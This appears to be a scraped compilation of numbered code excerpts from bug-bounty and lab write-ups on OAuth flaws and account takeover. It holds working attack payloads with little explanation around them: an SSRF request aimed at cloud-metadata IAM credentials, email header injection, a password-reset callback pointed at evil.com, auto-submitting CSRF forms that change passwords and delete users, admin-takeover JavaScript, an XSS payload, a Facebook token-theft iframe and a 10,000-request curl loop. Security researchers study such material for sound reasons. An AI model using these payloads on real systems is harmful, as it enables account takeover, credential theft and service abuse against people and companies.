Sec-Fetch-Dest: empty
Sec-Fetch-Mode: cors
Sec-Fetch-Site: cross-site
Te: trailers
{"ClientId":"1mf0i80fpuq6mqv5pmgpjb8veg","Username":"lasas28845@galcake.com","ConfirmationCode":"865732","Password":"shamim017"}
```

## 59. How Broken OAuth Flows Turn Into One-Click Account Takeovers
- Source: `telegram writeups (verbatim excerpts)`

```
GET /authorize?
    client_id=photovault&
    redirect_uri=https%3A%2F%2Fphotovault.example%2Foauth%2Fcallback&
    response_type=code&
    scope=openid%20profile
```

## 60. How Broken OAuth Flows Turn Into One-Click Account Takeovers
- Source: `telegram writeups (verbatim excerpts)`

```
received_state = request.args["state"]
expected_state = session.get("oauth_state")
```

## 61. How Broken OAuth Flows Turn Into One-Click Account Takeovers
- Source: `telegram writeups (verbatim excerpts)`

```
# This proves nothing:
if request.args.get("state"):
    accept()
```

## 62. How Broken OAuth Flows Turn Into One-Click Account Takeovers
- Source: `telegram writeups (verbatim excerpts)`

```
session["state"] = request.args["state"]
if request.args["state"] == session["state"]:
    accept()  # attacker controls both sides of this comparison
```

## 63. How Broken OAuth Flows Turn Into One-Click Account Takeovers
- Source: `telegram writeups (verbatim excerpts)`

```
code_verifier (random secret, kept client-side)
        ↓ SHA-256, base64url
code_challenge (sent in the authorization request)
```

## 64. How Broken OAuth Flows Turn Into One-Click Account Takeovers
- Source: `telegram writeups (verbatim excerpts)`

```
Browser → login transaction → authorization request → authorization server
   → authorization code → token exchange → identity → application account → session
```

## 65. 21.3 Lab
- Source: `telegram writeups (verbatim excerpts)`

```
POST /reg HTTP/1.1
Host: oauth-YOUR-OAUTH-SERVER.oauth-server.net
Content-Type: application/json
{
    "redirect_uris" : [
        "https://example.com"
    ]
}
```

## 66. 21.3 Lab
- Source: `telegram writeups (verbatim excerpts)`

```
POST /reg HTTP/1.1
Host: oauth-YOUR-OAUTH-SERVER.oauth-server.net
Content-Type: application/json
{
    "redirect_uris" : [
        "https://example.com"
    ],
    "logo_uri" : "http://169.254.169.254/latest/meta-data/iam/security-credentials/admin/"
}
```

## 67. A trivial OTP Bypass Based On Business Logic Abuse
- Source: `telegram writeups (verbatim excerpts)`

```
POST /mapi/v3/oauth/token HTTP/2
Host: redacted.com
Content-Type: application/json; charset=utf-8
Accept: application/json
Accept-Encoding: gzip, deflate
Content-Length: 179
{"grant_type":"password","gsm":"55555555","pin":"123456","client_id":"******","client_secret":"*****"}
```

## 68. HubSpot Full Account Takeover in Bug Bounty
- Source: `telegram writeups (verbatim excerpts)`

```
<?php
//It's a simple example of using the mail function
if(isset($_POST['email'])) {
  $to= $_POST['email'];  
  $subject= "Forgot Registration Number";
  $message = "
  <html>
  <body>
  <h1>Example: to login into your account</h1> 
  click on this magic link
  <a>https://growanz.hubspot.com/login?registration=$RegesNum&email=$to</a>
  <html>
  <body>";
  $subject = 'Reset Password';
// Set SMTP headers
  $additional_headers = "From: noreply@growanz.hubspot.com\n" . 
  "Content-type: text/html;";
  $additional_params = "";
  mail($to, $subject, $message, $additional_headers, $additional_params); 
}
?>
```

## 69. HubSpot Full Account Takeover in Bug Bounty
- Source: `telegram writeups (verbatim excerpts)`

```
// HPP chain with Bypass the mail() function protection against email header injection
{"email":"Victim@mail.com\r\n \ncc: Attacker@mail.com","email":"Victim@mail.com"}
{"email":"Victim@mail.com","email":"Victim@mail.com\r\n \ncc: Attacker@mail.com"}
```

## 70. 0-Click Account Takeover via OAuth Misconfiguration
- Source: `telegram writeups (verbatim excerpts)`

```
POST /api/membership/external-login HTTP/2
Host: www.Redacted.com
Cookie:  [Redacted]
User-Agent: [Redacted]
Accept: */*
Accept-Language: en-US,en;q=0.5
Accept-Encoding: gzip, deflate, br
Referer: https://www.Redacted.com/login?returnurl=%2Faccount
Content-Type: application/json
Request-Context:  [Redacted]
Request-Id: [Redacted]
Traceparent: [Redacted]
Content-Length: 1617
Origin: https://www.Redacted.com
Sec-Fetch-Dest: empty
Sec-Fetch-Mode: cors
Sec-Fetch-Site: same-origin
Te: trailers
{"externalService":1,"accessToken":"[Redacted]","userID":"[Redacted]","email":"example@gmail.com","name":"Example","isPersistent":true,"isShoppingCart":false,"referrer":5,"RedactedAppCode":"","RedactedAppTimeToken":0,"RedactedUserGuid":"","RedactedAppLoginToken":"","pageNodeGUID":"[Redacted]","firstUTMSource":"","firstUTMMedium":"","firstUTMCampaign":"","lastUTMSource":"","lastUTMMedium":"","lastUTMCampaign":""}
```

## 71. Exposing an OAuth Token Weakness in Amazon’s Mobile App
- Source: `telegram writeups (verbatim excerpts)`

```
curl -X GET https://api.amazon.com/user/profile \
     -H "Authorization: Bearer <ACCESS_TOKEN>"
```

## 72. Title
- Source: `telegram writeups (verbatim excerpts)`

```
POST /api/signup  
{ "username": "hacker", "role": "admin", "email_verified": true }
```

## 73. Admin Account Takeover in Netflix Dispatch Project
- Source: `telegram writeups (verbatim excerpts)`

```
if user_in.role:
        # New user role is provided
        user_organization_role = user.get_organization_role(organization)
        if user_organization_role != user_in.role:
            # New user role provided is different than current user role
            current_user_organization_role = current_user.get_organization_role(organization)
            if current_user_organization_role != UserRoles.owner:
                # We don't allow the role change if user requesting the change does not have owner role
                raise HTTPException(
                    status_code=status.HTTP_403_FORBIDDEN,
                    detail=[
                        {
                            "msg": "You don't have permissions to update the user's role. Please, contact the organization's owner."
                        }
                    ],
                )
    # add organization information
    user_in.organizations = [
        UserOrganization(role=user_in.role, organization=OrganizationRead(name=organization))
    ]
    # we currently only allow user password changes via CLI, not UI/API.
    user_in.password = None
    return update(db_session=db_session, user=user, user_in=user_in)
```

## 74. One Tap, No Password
- Source: `telegram writeups (verbatim excerpts)`

```
public final String toRawJsFunction() {
    StringBuilder sb = new StringBuilder("javascript:");
    sb.append(functionName); // "getParams"
    sb.append("('");
    return appendClosing(payload, "')", sb);
}
```

## 75. One Tap, No Password
- Source: `telegram writeups (verbatim excerpts)`

```
public final String toRawJsFunction() {
    StringBuilder sb = new StringBuilder("javascript:");
    sb.append(functionName); // "getParams"
    sb.append("('");
    return appendClosing(payload, "')", sb);
}
```

## 76. How a Single Parameter Led to Two ATO Cases
- Source: `telegram writeups (verbatim excerpts)`

```
POST /auth/resetpassword HTTP/2
Host: api.example.com
User-Agent: Mozilla/5.0
Accept: application/json
Content-Type: application/json
Origin: https://app.example.com
Referer: https://app.example.com
{"Email":"victim@example.com","CallbackUrl":"https://evil.com/auth/reset-password"}
```

## 77. 21.5 Lab
- Source: `telegram writeups (verbatim excerpts)`

```
<script>
    if (!document.location.hash) {
        window.location = 'https://oauth-YOUR-OAUTH-SERVER-ID.oauth-server.net/auth?client_id=YOUR-LAB-CLIENT-ID&redirect_uri=https://YOUR-LAB-ID.web-security-academy.net/oauth-callback/../post/next?path=https://YOUR-EXPLOIT-SERVER-ID.exploit-server.net/exploit/&response_type=token&nonce=399721827&scope=openid%20profile%20email'
    } else {
        window.location = '/?'+document.location.hash.substr(1)
    }
</script>
```

## 78. Account takeover with a sad ending
- Source: `telegram writeups (verbatim excerpts)`

```
POST /internal_api/app.php?UserId=992117 HTTP/2
Host: account.secret.com
Cookie: <cookies>
Accept-Language: en-US,en;q=0.5
Accept-Encoding: gzip, deflate
Content-Type: application/x-www-form-urlencoded; charset=UTF-8
X-Requested-With: XMLHttpRequest
Content-Length: 913
Origin: https://account.secret.com
Referer: https://account.secret.com/app/Settings/Users
Sec-Fetch-Dest: empty
Sec-Fetch-Mode: cors
Sec-Fetch-Site: same-origin
Te: trailers
ExpectedUserId=992117&Token=1_Owq6c3dd6d9xnxw&Parameters=
$7B%22User
Id%22%3A%22992123%22%2C%22FirstName\22%3A%22Lov%22%2C%22LastName\22%3A%22Priv$22%2C%22Email%22%3A%22porakas314%40
agafx.com%22%2C%22 Is Admin\22%3Afalse%2C%22LimitedUser Permissions 22%3A%5B%7B%22ServiceName÷22%3A%22A11Deletions%22%2C%22ISA llowed%22%3Atrue%7D%5D%2C%22BlockExports%22%3Afalse%2C%22Other User Contact Permissions%22%3A%5B%7B%22 User Id%22%3A%22992117%22 $2C%22Access%22%3A%22None%22%7D%5D%2C%22Contact Permissions%22%3A%5B%7B%22 User Id%22%3A%22992117%22%2C%22Access 22%3A%22Write $22%7D%5D%2C%22Other UserCalendar Permissions%22%3A%5B%7B%22 User Id%22%3A%22992117%22%2C%22Access 22%3A%22None%22%7D%5D%2C%22C
alendar Permissions%22%3A%5B%7B%22UserId%22%3A%22992117%22%2C%22Access 22%3A%22Write%22%7D%5D%2C%22SelectedUsers%22%3A%5B%5D
$2C%22UserFilter%22%3A%22%22%2C%22AccessLevel%22%3A%22Write%22%7D&Function-AdminUpdate User &VersionNumber=3.7.1.17|essionTimeout%22%3A10080%2C%22DateCreated%22%3A%222024-05-02T05%3A21%3A08-04%3A00%22%2C%22DateArchived%22%3Anull%2C%22IsAdmin%22%3Atrue%2C%22IsOwner%22%3Atrue%2C%22BlockExports%22%3Afalse%2C%22LimitedUserPermissions%22%3A%5B%5D%2C%22DateLastActivity%22%3A%222024-05-04T07%3A22%3A25-04%3A00%22%2C%22IsLockedOut%22%3Afalse%2C%22ContactAccess%22%3A%22Write%22%2C%22CalendarAccess%22%3A%22Write%22%2C%22UserAvatarUrl%22%3A%22https%3A%2F%2Fimage-thumbnails.secret.com%2F991064%2FUA%2F200x200%2F1106116369%22%2C%22CanResendWelcomeEmail%22%3Anull%2C%22Timezone%22%3A%22America%2FNew_York%22%7D&Calls%5B0%5D%5BCallbackId%5D=0kt9w0%3cimg%20src%3da%20onerror%3dalert(1)%3edak6grzgwho&VersionNumber=3.7.1.17&Features%5BNewContactSearch%5D=false&Features%5BPdfLambda%5D=false&Features%5BNewApiSearch%5D=false&Features%5B3_9%5D=true&Features%5BLimitContactActivity%5D=false&Features%5BEsPipelineReport%5D=false&Features%5BElasticsearchSoftphone%5D=false&Features%5BPipelineReport_React%5D=true&Features%5BNewBulkActions%5D=false&Features%5BPipelineReportBulkActions%5D=false&Features%5BRichTextContactNotes%5D=false&Features%5B3_9_Welcome_Video%5D=false&Features%5BPaddleBilling%5D=true
```

## 79. Account takeover with a sad ending
- Source: `telegram writeups (verbatim excerpts)`

```
POST /internal_api/app.php?BatchRequest=true&UserId=992117 HTTP/2
Host: account.secret.com
Cookie: cookies
Accept: */*
Accept-Language: en-US,en;q=0.5
Accept-Encoding: gzip, deflate
X-Requested-With: XMLHttpRequest
Origin: https://account.secret.com
Referer: https://account.secret.com/app/Settings/Profile
Sec-Fetch-Dest: empty
Sec-Fetch-Mode: cors
Sec-Fetch-Site: same-origin
Te: trailers
ExpectedUserId=991064&Token=1_q70cms8pt55c1cx&Calls%5B0%5D%5BFunction%5D=UpdateUser&Calls%5B0%5D%5BParameters%5D=%7b%22UserId%22%3a%22991064%22%2c%22FirstName%22%3a%22Dummy%22%2c%22LastName%22%3a%22Account%22%2c%22Email%22%3a%22admin@gmail.com%22%2c%22HasGoogleOpenId%22%3afalse%2c%22SessionTimeout%22%3a10080%2c%22DateCreated%22%3a%222024-05-05T12%3a35%3a19-04%3a00%22%2c%22DateArchived%22%3anull%2c%22IsAdmin%22%3atrue%2c%22IsOwner%22%3atrue%2c%22BlockExports%22%3afalse%2c%22LimitedUserPermissions%22%3a%5b%5d%2c%22DateLastActivity%22%3a%222024-05-05T15%3a04%3a42-04%3a00%22%2c%22IsLockedOut%22%3afalse%2c%22ContactAccess%22%3a%22Write%22%2c%22CalendarAccess%22%3a%22Write%22%2c%22UserAvatarUrl%22%3a%22%22%2c%22CanResendWelcomeEmail%22%3anull%2c%22Timezone%22%3a%22America%2fNew_York%22%2c%22NewPassword%22%3a%22Attacker%401234%22%2c%22OldPassword%22%3anull%7d&Calls%5B0%5D%5BCallbackId%5D=0&Calls%5B1%5D%5BFunction%5D=UpdateSessionTimeout&Calls%5B1%5D%5BParameters%5D=%7B%22SessionTimeout%22%3A10080%7D&Calls%5B1%5D%5BCallbackId%5D=1&Calls%5B2%5D%5BFunction%5D=UpdatePassword&Calls%5B2%5D%5BParameters%5D=%7B%22NewPassword%22%3A%22Attacker%401234%22%7D&Calls%5B2%5D%5BCallbackId%5D=2&VersionNumber=3.7.1.17&Features%5BNewContactSearch%5D=false&Features%5BPdfLambda%5D=false&Features%5BNewApiSearch%5D=false&Features%5B3_9%5D=true&Features%5BLimitContactActivity%5D=false&Features%5BEsPipelineReport%5D=false&Features%5BElasticsearchSoftphone%5D=false&Features%5BPipelineReport_React%5D=true&Features%5BNewBulkActions%5D=false&Features%5BPipelineReportBulkActions%5D=false&Features%5BRichTextContactNotes%5D=false&Features%5B3_9_Welcome_Video%5D=false&Features%5BPaddleBilling%5D=true
```

## 80. FB OAuth Misconfiguration Leads to Takeover any Account
- Source: `telegram writeups (verbatim excerpts)`

```
POST /api/v2/auth/loginsignup/fb/go/st1 HTTP/2
Host: sub.redacted.com
Cookie:TOKEN
Accept: */*
Accept-Language: en-US,en;q=0.5
Accept-Encoding: gzip, deflate
Content-Type: application/x-www-form-urlencoded
Content-Length: 320
Origin: https://sub.redacted.com
Referer: https://sub.redacted.com/signup
Sec-Fetch-Dest: empty
Sec-Fetch-Mode: cors
Sec-Fetch-Site: same-origin
Te: trailers
from=fb&id=342605898746434&name=Ashraf&email=undefined&idToken=TOKEN
```

## 81. Account takeover through password reset functionality
- Source: `telegram writeups (verbatim excerpts)`

```
POST /api/Membership/ResetPassword HTTP/2
Host: apisub.target.com
Content-Length: 302
Sec-Ch-Ua: "Chromium";v="121", "Not A(Brand";v="99"
Accept: application/json, text/javascript, */*; q=0.01
Content-Type: application/x-www-form-urlencoded; charset=UTF-8
Sec-Ch-Ua-Mobile: ?0
User-Agent: Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/121.0.6167.160 Safari/537.36
Sec-Ch-Ua-Platform: "Windows"
Origin: https://sub.target.com
Sec-Fetch-Site: cross-site
Sec-Fetch-Mode: cors
Sec-Fetch-Dest: empty
Referer: https://sub.target.com/
Accept-Encoding: gzip, deflate, br
Accept-Language: en-US,en;q=0.9
Priority: u=1, i
Email=rewscel-account%40notreal.email&Username=rewscel-account%40notreal.email&Url=https%3A%2F%2Fsub.target.com%2Fen&UrlSiteCollection=https%3A%2F%2Fsub.target.com&Language=en-US&SiteName=REDACTED&ConnectionString=REDACTED
```

## 82. ATO | How I exploited security issue to take over admin account
- Source: `telegram writeups (verbatim excerpts)`

```
let p = 'newpaasword';
f = ()=>{u=fetch('/v2/rest/user').then((r)=>r.json()).then((r)=>(u=r));console.log(JSON.stringify({...u[1],verify_password:p,password:p}));fetch('/v2/rest/user/item/id/2',{method:'GET',body:{...u[1],verify_password:p,change_password:1,password:p},method:'PUT'}).then(e=>e.json()).then(r=>console.log(r))}
setTimeout(f,1000)
```

## 83. ATO | How I exploited security issue to take over admin account
- Source: `telegram writeups (verbatim excerpts)`

```
e='xxxxxxxxxxxxx@gmail.com';
  f=()=>{fetch('/v2/rest/user').then((r) => r.json()).then((u) => {fetch('/v2/rest/user/item/id/1',body: JSON.stringify({...u[0],email: e,group: 'admin', password: false}), method: 'PUT'});});};
  setTimeout(f, 1000);
```

## 84. ATO | How I exploited security issue to take over admin account
- Source: `telegram writeups (verbatim excerpts)`

```
let ct='csrf',e='xxxxxxxxx@gmail.com';
  document.querySelectorAll('a').forEach((e) => {if (e.innerText == 'Sign out') {ct = e.href.split('_csrf_token=')[1];}});
  f=()=>{fetch('/v2/rest/user', { headers: { 'X-Csrf-Token': ct } }).then((r) => r.json()).then((u) => {fetch('/v2/rest/user/item/id/1', {headers: { 'X-Csrf-Token': ct },body: JSON.stringify({...u[0],email: e,group: 'admin',password: false}),method: 'PUT'});});};
  setTimeout(f, 1000);
```

## 85. Facebook OAuth Vulnerability Worth $55,000
- Source: `telegram writeups (verbatim excerpts)`

```
var app_id = '124024574287414',
app_domain = 'www.instagram.com';
var exploit_url = 'https://www.facebook.com/connect/ping?client_id=' + app_id + '&redirect_uri=https%3A%2F%2Fstaticxx.facebook.com%2Fconnect%2Fxd_arbiter%2Fr%2F7SWBAvHenEn.js%3Fversion%3D44%23origin%3Dhttps%253A%252F%252F' + app_domain;
var i = document.createElement('iframe');
i.setAttribute('id', 'i');
i.setAttribute('style', 'display:none;');
i.setAttribute('src', exploit_url);
document.body.appendChild(i);
window.addEventListener('OAuth', function(FB) {
  alert(FB.data.name);
}, !1);
```

## 86. Account Takeover worth of $2500
- Source: `telegram writeups (verbatim excerpts)`

```
POST /<organizationID>/addEmail/<DemoUserID>/ HTTP/2
Host: redacted.com
User-Agent: Mozilla/5.0 (Windows NT 10.0; Win64; x64; rv:106.0) Gecko/20100101 Firefox/106.0
Accept: application/json
Accept-Language: en
Accept-Encoding: gzip, deflate
Content-Type: application/json
Token: 123abc
Content-Length: 40
Origin: https://redacted.com
Referer: https://redacted.com/
{
  "email":"attacker@email.com"
}
```

## 87. Account Takeover worth of $2500
- Source: `telegram writeups (verbatim excerpts)`

```
HTTP/2 403 Forbidden
Date: Tue, 15 Nov 2022 14:44:25 GMT
Content-Type: application/json
Content-Length: 76
Pragma: no-cache
Vary: Origin
Vary: Access-Control-Request-Method
Vary: Access-Control-Request-Headers
X-Content-Type-Options: nosniff
{
  "message":"You don't have access to this.",
}
```

## 88. Account Takeover worth of $2500
- Source: `telegram writeups (verbatim excerpts)`

```
POST /<organizationID>/addEmail/<DemoUserID>/../<UserID>/ HTTP/2
Host: redacted.com
User-Agent: Mozilla/5.0 (Windows NT 10.0; Win64; x64; rv:106.0) Gecko/20100101 Firefox/106.0
Accept: application/json
Accept-Language: en
Accept-Encoding: gzip, deflate
Content-Type: application/json
Token: 123abc
Content-Length: 40
Origin: https://redacted.com
Referer: https://redacted.com/
{
  "email":"attacker@email.com"
}
```

## 89. Account Takeover worth of $2500
- Source: `telegram writeups (verbatim excerpts)`

```
HTTP/2 200 OK
Date: Tue, 15 Nov 2022 14:43:32 GMT
Content-Type: application/json
Content-Length: 2
Vary: Access-Control-Request-Method
Vary: Access-Control-Request-Headers
X-Content-Type-Options: nosniff
{
}
```

## 90. Turning Disclosed Bug Bounty Reports into a Skill Claude Can Execute
- Source: `telegram writeups (verbatim excerpts)`

```
This skill applies when you observe:
- A URL parameter that looks like a redirect target: `redirect=`, `url=`,
  `next=`, `return=`, `goto=`, `dest=`, `redirect_uri=`
- A `Location` header in a 3xx response that echoes a request parameter
- An OAuth/SSO flow with a `redirect_uri`/`return_to`-style parameter
```

## 91. From Shodan Recon to Multiple Security Flaws in the Same Program
- Source: `telegram writeups (verbatim excerpts)`

```
POST /EditUserInfo.tcl HTTP/1.1
Host: [redacted].it.target.com
Cookie: <Cookie>
Content-Length: 155
Cache-Control: max-age=0
Origin: https://[redacted].it.target.com
Content-Type: application/x-www-form-urlencoded
Upgrade-Insecure-Requests: 1
Accept: text/html,application/xhtml+xml,application/xml;q=0.9,image/avif,image/webp,image/apng,*/*;q=0.8,application/signed-exchange;v=b3;q=0.7
Sec-Fetch-Site: same-origin
Sec-Fetch-Mode: navigate
Sec-Fetch-User: ?1
Sec-Fetch-Dest: document
Referer: https://[redacted].it.target.com/EditUserInfo.tcl
Accept-Encoding: gzip, deflate, br
Accept-Language: en-US,en;q=0.9,ar;q=0.8,ak;q=0.7
Priority: u=0, i
Connection: keep-alive
login=<login_name>&user_mode=external&user_name=<user_name>&company=<company>&customer_id=<customer_id>&phone=<phone_number>&fax=&email=<email>&update_user=Update+%C2%BB
```

## 92. From Shodan Recon to Multiple Security Flaws in the Same Program
- Source: `telegram writeups (verbatim excerpts)`

```
<html>
 <body>
  <form method="POST" action="https://[redacted].it.target.com/EditUserInfo.tcl">
   <input type="hidden" name="login" value=""/>
   <input type="hidden" name="user_mode" value="external"/>
   <input type="hidden" name="user_name" value="attacker"/>
   <input type="hidden" name="company" value="company"/>
   <input type="hidden" name="customer_id" value="1234"/>
   <input type="hidden" name="phone" value="123456789"/>
   <input type="hidden" name="fax" value="451324"/>
   <input type="hidden" name="email" value="attacker@evil.com"/>
   <input type="hidden" name="update_user" value="Update+%C2%BB"/>
  </form>
  <script>
      document.forms[0].submit();
  </script>
 </body>
<html>
```

## 93. From Shodan Recon to Multiple Security Flaws in the Same Program
- Source: `telegram writeups (verbatim excerpts)`

```
<html>
 <body>
  <form method="POST" action="https://[redacted].it.target.com/EditUserInfo.tcl">
   <input type="hidden" name="login" value="attacker"/>
   <input type="hidden" name="password" value="attacker"/>
   <input type="hidden" name="password2" value="attacker"/>
   <input type="hidden" name="change_password" value="Change+Password+%C2%BB"/>
  </form>
  <script>
      document.forms[0].submit();
  </script>
 </body>
<html>
```

## 94. From Shodan Recon to Multiple Security Flaws in the Same Program
- Source: `telegram writeups (verbatim excerpts)`

```
<html>
 <body>
  <form method="POST" action="https://[redacted].it.target.com/EditUserInfo.tcl">
   <input type="hidden" name="login" value="attacker"/>
   <input type="hidden" name="user_mode" value="external"/>
   <input type="hidden" name="user_name" value="attacker"/>
   <input type="hidden" name="company" value="company"/>
   <input type="hidden" name="customer_id" value="123"/>
   <input type="hidden" name="phone" value="123456789"/>
   <input type="hidden" name="fax" value="436"/>
   <input type="hidden" name="email" value="attacker@evil.com"/>
   <input type="hidden" name="delete_user" value="Delete+%C2%BB"/>
  </form>
  <script>
      document.forms[0].submit();
  </script>
 </body>
<html>
```

## 95. How I Hacked an Entire Company’s IT Infrastructure by Uncovering a Critical Bug Through Effective…
- Source: `telegram writeups (verbatim excerpts)`

```
for i in {1..10000}; do
  curl -X GET "https://platform.cloud.coveo.com/rest/search/v2?organizationId={clientId}&q=*" \
    -H "Authorization: Bearer {accesstoken}" \
    -H "Content-Type: application/json";
done
```

## 96. How I Hacked an Entire Company’s IT Infrastructure by Uncovering a Critical Bug Through Effective…
- Source: `telegram writeups (verbatim excerpts)`

```
import requests
# Define the authentication parameters
tenant_id = "{tenant_id}"
client_id = "{client_id}"
client_secret = "{client_secret}"
scope = "https://sub.cloudapp.domain.com/.default"
# URL to get the OAuth token
token_url = f"https://login.microsoftonline.com/{tenant_id}/oauth2/v2.0/token"
# Define the request payload
payload = {
    "grant_type": "client_credentials",
    "client_id": client_id,
    "client_secret": client_secret,
    "scope": scope
}
# Make a POST request to get the token
response = requests.post(token_url, data=payload)
# Check if the request was successful
if response.status_code == 200:
    # Parse the JSON response
    token_response = response.json()
    access_token = token_response.get("access_token")
    print("Access Token:", access_token)
else:
    # If the request failed, print the error
    print("Failed to get the access token:", response.status_code, response.text)
```
